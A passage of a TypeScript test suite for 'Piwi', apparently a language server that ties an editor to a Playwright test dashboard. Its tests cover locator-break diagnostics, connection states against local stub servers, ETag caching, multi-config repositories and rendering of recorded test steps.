      // A rename in the open file breaks a locator, against the file as HEAD holds it.
      const renamed = COMPONENT.replace('Pay now', 'Pay');
      await headClient.sendNotification('textDocument/didOpen', {
        textDocument: { uri: component, languageId: 'vue', version: 1, text: renamed },
      });
      const broken = await waitFor(() => published.get(component)?.find((d) => d.code === 'locator-break'));
      expect(broken.message).toContain('"Pay now" → "Pay"');

      // Committed, the rename breaks nothing: HEAD holds it.
      fs.writeFileSync(path.join(other, 'src/components/CheckoutButton.vue'), renamed);
      const committedAt = Date.now();
      git('commit', '-q', '-am', 'rename');
      await waitFor(() => (published.get(component)?.length === 0 ? true : undefined));
      expect(Date.now() - committedAt).toBeLessThan(3_000);

      // Checked out, a branch without a run shows the default branch's run, and says which branch is checked out.
      const checkedOutAt = Date.now();
      git('checkout', '-q', '-b', 'feature/switch');
      const switched = await waitFor(() => statuses.find((s) => s.contexts[0]?.checkedOut === 'feature/switch'));
      expect(Date.now() - checkedOutAt).toBeLessThan(3_000);
      expect(switched.contexts[0]).toMatchObject({ branch: 'main', checkedOut: 'feature/switch', run: { id: 41 } });
    } finally {
      stopHead();
      headClient.dispose();
      fs.rmSync(other, { recursive: true, force: true });
    }
  });
});

describe('the desktop app chosen with Connect', () => {
  test('comes before the instance the environment names, which the status keeps, and says so', async () => {
    const desktopFile = path.join(dir, '.desktop-chosen.json');
    fs.writeFileSync(desktopFile, JSON.stringify({ url, token: 'pd_desktop', projects: [{ id: 7, path: dir }] }));
    // The team's instance, not reachable from here.
    const team = 'http://127.0.0.1:9';
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopChosen = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: team, PIWI_DESKTOP_CONFIG: desktopFile },
      debounceMs: 10,
    });
    const chosenClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    const notified: StatusResult[] = [];
    chosenClient.onNotification('piwi/statusChanged', (s: StatusResult) => {
      notified.push(s);
    });
    chosenClient.listen();
    try {
      await chosenClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await chosenClient.sendNotification('initialized', {});
      const before = await waitFor(() => notified.find((s) => s.contexts[0]?.problem));
      expect(before.contexts[0]).toMatchObject({ source: 'environment', serverUrl: team, connected: false });
      expect(before.desktopUrl).toBe(url);

      await chosenClient.sendNotification('piwi/setCredentials', { desktop: true });
      const after = await waitFor(() => notified.find((s) => s.contexts[0]?.connected));
      expect(after.contexts[0]).toMatchObject({
        source: 'desktop',
        serverUrl: url,
        projectName: 'Acme Mugs',
        instance: { serverUrl: team, source: 'environment' },
      });
    } finally {
      fs.rmSync(desktopFile, { force: true });
      stopChosen();
      chosenClient.dispose();
    }
  });
});

describe('what keeps a context from the instance’s data', () => {
  /** An instance between the service and the stub: down, refusing every key, or the stub with an ETag on its index. */
  let mode: 'down' | 'not-running' | 'refused' | 'up' = 'refused';
  /** The failures' healing: an error of the instance, held until released, or answered by the stub. */
  let healing: 'down' | 'held' | 'up' = 'up';
  let releaseHealing: (() => void) | null = null;
  const asked: string[] = [];
  let gate: http.Server;
  let gateUrl = '';

  beforeAll(async () => {
    gate = http.createServer((req, res) => {
      if (mode === 'not-running') {
        res.statusCode = 503;
        return res.end(JSON.stringify({ statusCode: 503, data: { errorCode: 'INSTANCE_NOT_RUNNING' } }));
      }
      if (mode !== 'up') {
        res.statusCode = mode === 'down' ? 503 : 401;
        return res.end('{}');
      }
      if (/^\/api\/test-run-cases\/\d+\/locator-healing/.test(req.url ?? '') && healing !== 'up') {
        if (healing === 'down') {
          res.statusCode = 503;
          return res.end('{}');
        }
        const held = new Promise<void>((resolve) => (releaseHealing = resolve));
        void held.then(() => server.emit('request', req, res));
        return;
      }
      if ((req.url ?? '').startsWith('/api/projects/7/locator-index')) {
        const etag = req.headers['if-none-match'];
        if (etag) asked.push(String(etag));
        if (etag === '"index-1"') {
          res.statusCode = 304;
          return res.end();
        }
        res.setHeader('ETag', '"index-1"');
      }
      server.emit('request', req, res);
    });
    await new Promise<void>((resolve) => gate.listen(0, '127.0.0.1', resolve));
    gateUrl = `http://127.0.0.1:${(gate.address() as AddressInfo).port}`;
  });

  afterAll(() => {
    gate.close();
  });

  test('is told apart, an instance that does not answer is read again soon, and an unchanged index is not', async () => {
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopGate = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: gateUrl, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
      runPollMs: 60 * 60_000,
      unreachableRetryMs: 50,
    });
    const gateClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    const notified: StatusResult[] = [];
    gateClient.onNotification('piwi/statusChanged', (s: StatusResult) => {
      notified.push(s);
    });
    gateClient.listen();
    const last = () => notified[notified.length - 1]?.contexts[0];
    try {
      await gateClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await gateClient.sendNotification('initialized', {});
      const refused = await waitFor(() => (last()?.problemKind === 'refused' ? last() : undefined));
      expect(refused).toMatchObject({ connected: false, serverUrl: gateUrl });
      expect(refused!.problem).toContain('needs an API key (401)');

      mode = 'down';
      await gateClient.sendRequest('piwi/refresh');
      const down = await waitFor(() => (last()?.problemKind === 'unreachable' ? last() : undefined));
      expect(down!.problem).toContain(`Could not reach ${gateUrl}`);

      // A page in front of the instance that says it is not running: said so, and read again soon too.
      mode = 'not-running';
      await gateClient.sendRequest('piwi/refresh');
      const stopped = await waitFor(() => (last()?.problem?.includes('is not running') ? last() : undefined));
      expect(stopped).toMatchObject({ problemKind: 'unreachable' });
      expect(stopped!.problem).toBe(
        `${gateUrl}: the instance is not running: it is starting, or whoever runs it stopped it`,
      );

      // No refresh asked: the service reads the instance again on its own, soon.
      mode = 'up';
      const up = await waitFor(() => (last()?.connected ? last() : undefined));
      expect(up).toMatchObject({ projectName: 'Acme Mugs', problem: null, problemKind: null });
      expect(asked).toEqual([]);

      await gateClient.sendRequest('piwi/refresh');
      expect(asked).toContain('"index-1"');
      const status = (await gateClient.sendRequest('piwi/status')) as StatusResult;
      expect(status.contexts[0]).toMatchObject({ connected: true, locators: up!.locators });
      expect(up!.locators).toBeGreaterThan(0);
    } finally {
      stopGate();
      gateClient.dispose();
    }
  });

  test('a desktop app that does not prove its token is told apart from one that does not answer', async () => {
    // The app's port answers every request, as an older app or another program there does, and proves nothing.
    const other = http.createServer((_req, res) => {
      res.setHeader('Content-Type', 'application/json');
      res.end('[]');
    });
    await new Promise<void>((resolve) => other.listen(0, '127.0.0.1', resolve));
    const otherUrl = `http://127.0.0.1:${(other.address() as AddressInfo).port}`;
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopService = startServer(createConnection(toServer, toClient), {
      env: {
        PIWI_DASHBOARD_URL: otherUrl,
        PIWI_API_KEY: 'pd_desktop',
        PIWI_DESKTOP_KEY: '1',
        PIWI_PROJECT_NAME: 'Acme Mugs',
        PIWI_DESKTOP_CONFIG: '/nonexistent',
      },
      debounceMs: 10,
      runPollMs: 60 * 60_000,
    });
    const client = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    client.listen();
    try {
      await client.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await client.sendNotification('initialized', {});
      const context = await waitFor(async () => {
        const status = (await client.sendRequest('piwi/status')) as StatusResult;
        return status.contexts[0]?.problemKind ? status.contexts[0] : undefined;
      });
      expect(context).toMatchObject({ connected: false, problemKind: 'desktop-unproven' });
      expect(context.problem).toContain('Restart or update the desktop app');
    } finally {
      stopService();
      client.dispose();
      other.close();
    }
  });

  test('a quick fix waits for the instance a while at most, and asks again what failed', async () => {
    mode = 'up';
    healing = 'down';
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopGate = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: gateUrl, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
      runPollMs: 60 * 60_000,
      lookupWaitMs: 200,
    });
    const gateClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    type Published = { code?: string; range: unknown };
    const published = new Map<string, Published[]>();
    gateClient.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: Published[] }) => {
      published.set(p.uri, p.diagnostics);
    });
    gateClient.listen();
    try {
      await gateClient.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await gateClient.sendNotification('initialized', {});
      const page = uri('tests/pages/checkout.page.ts');
      await gateClient.sendNotification('textDocument/didOpen', {
        textDocument: { uri: page, languageId: 'typescript', version: 1, text: PAGE_OBJECT },
      });
      const failure = await waitFor(() => published.get(page)?.find((d) => d.code === 'ci-failure'));
      const titles = async () =>
        (
          (await gateClient.sendRequest('textDocument/codeAction', {
            textDocument: { uri: page },
            range: failure.range,
            context: { diagnostics: [failure] },
          })) as Array<{ title: string }>
        ).map((a) => a.title);
      const heal = "Piwi: heal with getByRole('row', { name: /Mug/ })";

      expect(await titles()).not.toContain(heal);
      // What failed is asked again, and waited for a while at most.
      healing = 'held';
      const start = Date.now();
      expect(await titles()).not.toContain(heal);
      expect(Date.now() - start).toBeLessThan(2_000);
      expect(releaseHealing).not.toBeNull();
      healing = 'up';
      releaseHealing!();
      await waitFor(async () => ((await titles()).includes(heal) ? true : undefined));
    } finally {
      releaseHealing?.();
      healing = 'up';
      stopGate();
      gateClient.dispose();
    }
  });
});

describe('the configs of one repository reading one project', () => {
  let downloads = 0;
  /** The reads of the project's latest run and of its flaky tests, by route. */
  const reads = new Map<string, number>();
  let gate: http.Server;
  let repo = '';
  let twoClient: MessageConnection;
  let stopTwo: () => void;

  beforeAll(async () => {
    gate = http.createServer((req, res) => {
      const read = /^\/api\/projects\/7\/(branch-failures|flaky-tests)\b/.exec(req.url ?? '')?.[1];
      if (read) reads.set(read, (reads.get(read) ?? 0) + 1);
      if ((req.url ?? '').startsWith('/api/projects/7/locator-index')) {
        if (req.headers['if-none-match'] === '"shared-1"') {
          res.statusCode = 304;
          return res.end();
        }
        downloads++;
        res.setHeader('ETag', '"shared-1"');
      }
      server.emit('request', req, res);
    });
    await new Promise<void>((resolve) => gate.listen(0, '127.0.0.1', resolve));
    const gateUrl = `http://127.0.0.1:${(gate.address() as AddressInfo).port}`;
    repo = fs.mkdtempSync(path.join(os.tmpdir(), 'piwi-two-configs-'));
    const files: Record<string, string> = {
      'playwright.config.ts': 'export default {};\n',
      'tests/rows.spec.ts': "import { test } from '@playwright/test';\n\ntest('removes a row', async () => {});\n",
      'tests/pages/checkout.page.ts': PAGE_OBJECT,
      'admin/playwright.config.ts': 'export default {};\n',
    };
    for (const [file, text] of Object.entries(files)) {
      fs.mkdirSync(path.dirname(path.join(repo, file)), { recursive: true });
      fs.writeFileSync(path.join(repo, file), text);
    }
    // One repository: the admin config finds the failure's page object from the repository's root too.
    execFileSync('git', ['init', '-q'], { cwd: repo });
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    stopTwo = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: gateUrl, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
      runPollMs: 60 * 60_000,
    });
    twoClient = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    twoClient.listen();
    await twoClient.sendRequest('initialize', {
      processId: null,
      rootUri: null,
      capabilities: {},
      workspaceFolders: [{ uri: pathToFileURL(repo).href, name: 'two' }],
    });
    await twoClient.sendNotification('initialized', {});
  });

  afterAll(() => {
    stopTwo?.();
    twoClient?.dispose();
    gate?.close();
    fs.rmSync(repo, { recursive: true, force: true });
  });

  /** The failures once both configs read their latest run, which each reads after its locator index. */
  const readFailures = () =>
    waitFor(async () => {
      const failures = (await twoClient.sendRequest('piwi/failures')) as FailuresResult;
      return failures.tree.length === 2 && failures.tree.every((n) => n.children.length > 0) ? failures : undefined;
    });

  test('download its locator index once, and show each failure once, from the config of its spec', async () => {
    const status = await waitFor(async () => {
      const s = (await twoClient.sendRequest('piwi/status')) as StatusResult;
      return s.contexts.length === 2 && s.contexts.every((c) => c.connected) ? s : undefined;
    });
    expect(status.contexts.map((c) => c.locators)).toEqual([2, 2]);
    expect(downloads).toBe(1);
    const failures = await readFailures();
    const shown = failures.items.filter((f) => f.title === 'removes a row');
    expect(shown.map((f) => [f.root, f.uri])).toEqual([
      [repo, pathToFileURL(path.join(repo, 'tests/pages/checkout.page.ts')).href],
    ]);
  });

  test('list the failures under a node per config, each with its own run, named by its folder', async () => {
    const admin = path.join(repo, 'admin');
    const status = (await twoClient.sendRequest('piwi/status')) as StatusResult;
    expect(status.contexts.map((c) => [c.root, c.label])).toEqual([
      [repo, path.basename(repo)],
      [admin, 'admin'],
    ]);
    const failures = await readFailures();
    expect(failures.tree.map((n) => [n.key, n.kind, n.label, n.description, n.root])).toEqual([
      [`context:${repo}`, 'context', path.basename(repo), 'Acme Mugs · 1 failing', repo],
      [`context:${admin}`, 'context', 'admin', 'Acme Mugs · 0 failing', admin],
    ]);
    const leaves = (nodes: FailuresResult['tree']): FailuresResult['tree'] =>
      nodes.flatMap((n) => (n.kind === 'failure' ? [n] : leaves(n.children)));
    const [shop, other] = failures.tree;
    expect(leaves([shop!]).map((n) => n.label)).toEqual(['removes a row']);
    // The admin config holds none of the run's failures: its run alone.
    expect(other!.children.map((n) => [n.key, n.kind, n.root])).toEqual([[`context:${admin}\nrun`, 'run', admin]]);
    expect(leaves([other!])).toEqual([]);
    expect(failures).toMatchObject({ runLabel: null, failing: 1 });
    expect(failures).not.toHaveProperty('run');
  });

  test('answer where Record a new test file goes from the config whose folder is at hand', async () => {
    const admin = path.join(repo, 'admin');
    for (const at of [pathToFileURL(admin).href, `${pathToFileURL(admin).href}/`]) {
      expect(await twoClient.sendRequest('piwi/newTestFile', { uri: at })).toEqual({
        uri: pathToFileURL(path.join(admin, 'recorded.spec.ts')).href,
        root: admin,
      });
    }
  });

  test('read its latest run and its flaky tests once for the refresh they make together', async () => {
    await waitFor(() => reads.get('flaky-tests'));
    // The other config's read, on its way or answered a moment before, is the same one.
    await new Promise((resolve) => setTimeout(resolve, 300));
    expect(Object.fromEntries(reads)).toEqual({ 'branch-failures': 1, 'flaky-tests': 1 });
  });
});

describe('a latest run the instance says did not change', () => {
  /** The `If-None-Match` of each `branch-failures` read, empty when it named none. */
  const asked: string[] = [];
  let gate: http.Server;
  let gateUrl = '';

  beforeAll(async () => {
    // The stub with an ETag on the project's latest run: a read naming it is a 304.
    gate = http.createServer((req, res) => {
      if ((req.url ?? '').startsWith('/api/projects/7/branch-failures?')) {
        const etag = String(req.headers['if-none-match'] ?? '');
        asked.push(etag);
        if (etag === '"failures-1"') {
          res.statusCode = 304;
          return res.end();
        }
        res.setHeader('ETag', '"failures-1"');
      }
      server.emit('request', req, res);
    });
    await new Promise<void>((resolve) => gate.listen(0, '127.0.0.1', resolve));
    gateUrl = `http://127.0.0.1:${(gate.address() as AddressInfo).port}`;
  });

  afterAll(() => {
    gate.close();
  });

  /** A service reading the stub through the gate, polling every `runPollMs`, and the titles of its failures. */
  async function connect(runPollMs: number) {
    asked.length = 0;
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stop = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: gateUrl, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
      runPollMs,
    });
    const client = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    client.listen();
    const failing = async () =>
      ((await client.sendRequest('piwi/failures')) as FailuresResult).items.map((f) => f.title);
    await client.sendRequest('initialize', {
      processId: null,
      rootUri: null,
      capabilities: {},
      workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
    });
    await client.sendNotification('initialized', {});
    await waitFor(async () => ((await failing()).includes('removes a row') ? true : undefined));
    return {
      client,
      failing,
      stop: () => {
        stop();
        client.dispose();
      },
    };
  }

  test('is asked with its ETag on the next poll, and a 304 keeps its failures', async () => {
    const { client, failing, stop } = await connect(200);
    try {
      expect(asked[0]).toBe('');
      const first = asked.length;
      await waitFor(() => (asked.length > first + 1 ? true : undefined));
      expect(asked.slice(1).every((etag) => etag === '"failures-1"')).toBe(true);
      expect(await failing()).toContain('removes a row');
      const status = (await client.sendRequest('piwi/runStatus')) as RunStatusResult;
      expect(status.contexts[0]?.run?.id).toBe(MAIN_RUN.id);
    } finally {
      stop();
    }
  });

  test('is asked with its ETag on piwi/refreshRun, which reads the instance again', async () => {
    const { client, failing, stop } = await connect(60 * 60_000);
    try {
      expect(asked).toEqual(['']);
      const status = (await client.sendRequest('piwi/refreshRun')) as RunStatusResult;
      expect(asked).toEqual(['', '"failures-1"']);
      expect(status.contexts[0]?.run?.id).toBe(MAIN_RUN.id);
      expect(await failing()).toContain('removes a row');
    } finally {
      stop();
    }
  });
});

describe('a change pushed to the client', () => {
  test('is a change from what the client read: a desktop app a read saw, gone since, is said gone', async () => {
    const desktopFile = path.join(dir, '.desktop-seen.json');
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopSeen = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: desktopFile },
      debounceMs: 10,
      // The discovery file is not watched here: only the read sees the app.
      desktopWatchMs: 60_000,
    });
    const seen = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    const notified: StatusResult[] = [];
    seen.onNotification('piwi/statusChanged', (s: StatusResult) => {
      notified.push(s);
    });
    seen.listen();
    try {
      await seen.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await seen.sendNotification('initialized', {});
      await waitFor(() => notified.find((s) => s.contexts[0]?.connected));
      fs.writeFileSync(desktopFile, JSON.stringify({ url: 'http://127.0.0.1:9', token: 'pd_desktop', projects: [] }));
      const read = (await seen.sendRequest('piwi/status')) as StatusResult;
      expect(read.desktopUrl).toBe('http://127.0.0.1:9');
      fs.rmSync(desktopFile);
      const before = notified.length;
      // The same status as the last one pushed, but not as the last one read.
      await seen.sendNotification('piwi/setCredentials', {});
      const after = await waitFor(() => notified.slice(before).find((s) => s.desktopUrl === null));
      expect(after.contexts[0]).toMatchObject({ connected: true, projectName: 'Acme Mugs' });
    } finally {
      fs.rmSync(desktopFile, { force: true });
      stopSeen();
      seen.dispose();
    }
  });
});

describe('jobs for the desktop app running beside a team instance', () => {
  test('offer Flake Lab on a flaky test, and say on a failure whose test has an untested suspect', async () => {
    const desktopFile = path.join(dir, '.desktop-beside.json');
    // The app runs, but the environment names the team instance, which the context reads.
    fs.writeFileSync(desktopFile, JSON.stringify({ url: 'http://127.0.0.1:9', token: 'pd_desktop', projects: [] }));
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    const stopBeside = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: desktopFile },
      debounceMs: 10,
    });
    const beside = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    const published = new Map<string, Array<{ code?: string; range: unknown; source?: string }>>();
    beside.onNotification('textDocument/publishDiagnostics', (p: { uri: string; diagnostics: never[] }) => {
      published.set(p.uri, p.diagnostics);
    });
    beside.listen();
    const openHere = (file: string, text: string) =>
      beside.sendNotification('textDocument/didOpen', {
        textDocument: { uri: uri(file), languageId: 'typescript', version: 1, text },
      });
    try {
      await beside.sendRequest('initialize', {
        processId: null,
        rootUri: null,
        capabilities: {},
        workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
      });
      await beside.sendNotification('initialized', {});
      await openHere('tests/checkout.spec.ts', fs.readFileSync(path.join(dir, 'tests/checkout.spec.ts'), 'utf8'));
      await openHere('tests/pages/checkout.page.ts', PAGE_OBJECT);

      const lines = await waitFor(async () => {
        const summary = (await beside.sendRequest('piwi/fileSummary', {
          uri: uri('tests/checkout.spec.ts'),
        })) as FileSummary;
        return summary.lines.some((l) => l.command?.command === 'piwi.desktopJob') ? summary.lines : undefined;
      });
      expect(lines.map((l) => l.title).slice(-4)).toEqual([
        'flaky 18% · top suspect: slow GET /api/cart (reproduced 7 of 10)',
        'Reproduce this flake',
        'Reproduce this flake in the desktop app',
        'Verify the flake fix',
      ]);
      expect(lines.find((l) => l.command?.command === 'piwi.desktopJob')!.command).toEqual({
        title: 'Reproduce this flake in the desktop app',
        command: 'piwi.desktopJob',
        arguments: [{ root: dir, testCaseId: 1, kind: 'flake-lab' }],
      });

      // The failure's node offers the desktop app's jobs, Flake Lab on its untested suspects among them; its light bulb
      // holds edits.
      const failures = (await beside.sendRequest('piwi/failures')) as FailuresResult;
      expect(failures.items.find((f) => f.executionId === 900)).toMatchObject({ untestedSuspects: true, source: 'ci' });
      const failure = await waitFor(() =>
        published.get(uri('tests/pages/checkout.page.ts'))?.find((d) => d.code === 'ci-failure'),
      );
      const actions = (await beside.sendRequest('textDocument/codeAction', {
        textDocument: { uri: uri('tests/pages/checkout.page.ts') },
        range: failure.range,
        context: { diagnostics: [failure] },
      })) as Array<{ title: string; command?: { command: string; arguments: unknown[] } }>;
      expect(actions.filter((a) => a.command?.command === 'piwi.desktopJob')).toEqual([]);
    } finally {
      fs.rmSync(desktopFile, { force: true });
      stopBeside();
      beside.dispose();
    }
  });
});

describe('recording from the editor', () => {
  const pay = (pageUrl: string): RecordedStep => ({
    action: 'fill',
    target: {
      tagName: 'input',
      role: 'textbox',
      accessibleName: 'Amount',
      testId: 'not-on-the-page',
      text: null,
      alternatives: [{ locator: "getByTestId('not-on-the-page')", method: 'getByTestId', score: 100 }],
    },
    value: '42',
    redacted: false,
    pageUrl,
    timestamp: 2,
  });
  const goto = (url: string): RecordedStep => ({
    action: 'goto',
    target: null,
    value: url,
    redacted: false,
    pageUrl: url,
    timestamp: 1,
  });
  const payNow: RecordedStep = {
    action: 'click',
    target: {
      tagName: 'button',
      role: 'button',
      accessibleName: 'Pay now',
      testId: null,
      text: 'Pay now',
      alternatives: [{ locator: "getByRole('button', { name: 'Pay now' })", method: 'getByRole', score: 90 }],
    },
    value: null,
    redacted: false,
    pageUrl: 'https://shop.test/checkout',
    timestamp: 3,
  };

  let recorder: MessageConnection;
  let stopRecorder: () => void;
  let distDir = '';
  const updates: RecordingUpdate[] = [];
  const launchers: Array<{ cwd: string; events: LauncherEvents; sent: ServiceToLauncher[] }> = [];
  const optionsRead: string[] = [];

  beforeAll(async () => {
    distDir = fs.mkdtempSync(path.join(os.tmpdir(), 'piwi-editor-dist-'));
    fs.writeFileSync(path.join(distDir, 'record-ide.js'), '');
    fs.writeFileSync(path.join(distDir, 'record-ide-messages.json'), JSON.stringify({ en: { a: { message: 'A' } } }));
    const toServer = new PassThrough();
    const toClient = new PassThrough();
    stopRecorder = startServer(createConnection(toServer, toClient), {
      env: { PIWI_DASHBOARD_URL: url, PIWI_PROJECT_NAME: 'Acme Mugs', PIWI_DESKTOP_CONFIG: '/nonexistent' },
      debounceMs: 10,
      distDir,
      readProjectOptions: async (configFile) => {
        optionsRead.push(configFile);
        return {
          configFile,
          rootDir: dir,
          projects: [{ name: 'chromium', testDir: path.join(dir, 'tests'), use: { baseURL: 'https://shop.test/' } }],
        };
      },
      launchRecorder: (cwd, events) => {
        const launcher = { cwd, events, sent: [] as ServiceToLauncher[] };
        launchers.push(launcher);
        return { send: (m) => launcher.sent.push(m), kill: () => {} };
      },
    });
    recorder = createMessageConnection(new StreamMessageReader(toClient), new StreamMessageWriter(toServer));
    recorder.onNotification('piwi/recordingChanged', (u: RecordingUpdate) => {
      updates.push(u);
    });
    recorder.listen();
    await recorder.sendRequest('initialize', {
      processId: null,
      rootUri: null,
      capabilities: {},
      workspaceFolders: [{ uri: pathToFileURL(dir).href, name: 'shop' }],
    });
    await recorder.sendNotification('initialized', {});
    await waitFor(async () => {
      const s = (await recorder.sendRequest('piwi/status')) as StatusResult;
      return s.contexts[0]?.connected ? s : undefined;
    });
  });

  afterAll(() => {
    stopRecorder?.();
    recorder?.dispose();
    fs.rmSync(distDir, { recursive: true, force: true });
  });

  const openHere = (file: string, text: string) =>
    recorder.sendNotification('textDocument/didOpen', {
      textDocument: { uri: uri(file), languageId: 'typescript', version: 1, text },
    });

  test('offers the page expressions at the caret, and where it is', async () => {
    const text = [
      "import { test } from '@playwright/test';",
      "test('approves', async ({ adminPage, userPage }) => {",
      "  await userPage.goto('/inbox');",
      '',
      '});',
    ].join('\n');
    await openHere('tests/approve.spec.ts', text);
    const result = (await recorder.sendRequest('piwi/pageCandidates', {
      uri: uri('tests/approve.spec.ts'),
      line: 3,
      character: 0,
    })) as PageCandidatesResult;
    expect(result).toEqual({
      context: 'test',
      default: 'userPage',
      candidates: [
        { expression: 'userPage', reason: 'used on line 3' },
        { expression: 'page', reason: "Playwright's page fixture" },
        { expression: 'adminPage', reason: 'may be a page object' },
      ],
    });
    const atTop = (await recorder.sendRequest('piwi/pageCandidates', {
      uri: uri('tests/approve.spec.ts'),
      line: 0,
      character: 0,
    })) as PageCandidatesResult;
    expect(atTop).toMatchObject({ context: 'file', default: 'userPage' });
  });

  test('answers what Record here writes at a line, for the code action that offers it there', async () => {
    const text = [
      "import { test } from '@playwright/test';",
      "test('approves', async ({ page }) => {",
      "  await page.goto('/inbox');",
      '});',
      '',
    ].join('\n');
    await openHere('tests/place.spec.ts', text);
    const at = (file: string, line: number) =>
      recorder.sendRequest('piwi/recordPlace', { uri: uri(file), line }) as Promise<RecordPlaceResult>;
    expect(await at('tests/place.spec.ts', 2)).toEqual({ place: 'steps', title: 'Piwi: record steps here…' });
    expect(await at('tests/place.spec.ts', 4)).toEqual({ place: 'test', title: 'Piwi: record a test here…' });
    // The imports, and a file that is no script, take no code action.
    expect(await at('tests/place.spec.ts', 0)).toEqual({ place: null, title: null });
    expect(await at('playwright.config.json', 0)).toEqual({ place: null, title: null });
  });

  test('answers where Record a new test file creates its spec, in the projects’ test folder as Playwright reads it', async () => {
    const asked = (params: object) => recorder.sendRequest('piwi/newTestFile', params) as Promise<NewTestFileResult>;
    // The workspace's root at hand: the test folder Playwright resolved, with the suffix its specs use.
    expect(await asked({ uri: pathToFileURL(dir).href })).toEqual({
      uri: pathToFileURL(path.join(dir, 'tests', 'recorded.spec.ts')).href,
      root: dir,
    });
    // A page object at hand: the test folder holding it.
    expect(await asked({ uri: uri('tests/pages/checkout.page.ts') })).toEqual({
      uri: pathToFileURL(path.join(dir, 'tests', 'recorded.spec.ts')).href,
      root: dir,
    });
    expect(await asked({})).toMatchObject({ root: dir });
    // A spec at hand in the test folder: beside it, with its suffix; one outside every test folder: the test folder.
    const extra = ['tests/admin/users.test.ts', 'examples/demo.spec.ts'];
    for (const file of extra) {
      fs.mkdirSync(path.dirname(path.join(dir, file)), { recursive: true });
      fs.writeFileSync(path.join(dir, file), '');
    }
    try {
      expect(await asked({ uri: uri('tests/admin/users.test.ts') })).toEqual({
        uri: pathToFileURL(path.join(dir, 'tests', 'admin', 'recorded.test.ts')).href,
        root: dir,
      });
      expect(await asked({ uri: uri('examples/demo.spec.ts') })).toEqual({
        uri: pathToFileURL(path.join(dir, 'tests', 'recorded.spec.ts')).href,
        root: dir,
      });
    } finally {
      fs.rmSync(path.join(dir, 'tests/admin'), { recursive: true, force: true });
      fs.rmSync(path.join(dir, 'examples'), { recursive: true, force: true });
    }
  });

  test('renders steps on the page expression at the caret, with their imports apart when asked', async () => {
    const steps = toStepsDocument(
      buildSession([goto('https://shop.test/checkout'), pay('https://shop.test/checkout')], 1),
    );
    const inPageObject = (await recorder.sendRequest('piwi/renderSteps', {
      uri: uri('tests/pages/checkout.page.ts'),
      steps: toStepsDocument(buildSession([goto('https://shop.test/checkout'), payNow], 1)),
      line: 2,
      character: 0,
    })) as RenderStepsResult;
    // The first line goes at the caret, the next ones take its line's indentation.
    expect(inPageObject.code).toBe(
      "await this.page.goto('/checkout');\n  await this.page.getByRole('button', { name: 'Pay now' }).click();",
    );
    expect(inPageObject.importEdit).toBeUndefined();

    const separate = (await recorder.sendRequest('piwi/renderSteps', {
      uri: uri('tests/checkout.spec.ts'),
      steps,
      imports: 'separate',
    })) as RenderStepsResult;
    expect(separate.importEdit).toEqual({
      range: { start: { line: 1, character: 0 }, end: { line: 1, character: 0 } },
      newText: "import { CheckoutPage } from 'tests/pages/checkout.page.ts';\n",
    });
    expect(separate.code).not.toContain('// Needs:');
    expect(separate.code).toContain("  await checkoutPage.pay('');");

    const comments = (await recorder.sendRequest('piwi/renderSteps', {
      uri: uri('tests/checkout.spec.ts'),
      steps,
    })) as RenderStepsResult;
    expect(comments.code).toContain("  // Needs: import { CheckoutPage } from 'tests/pages/checkout.page.ts';");
    expect(comments.importEdit).toBeUndefined();
  });

  test('renders steps sent outside any test as a new test, with the test import a file without one needs', async () => {
    const steps = toStepsDocument(buildSession([goto('https://shop.test/checkout'), payNow], 1));
    await openHere(
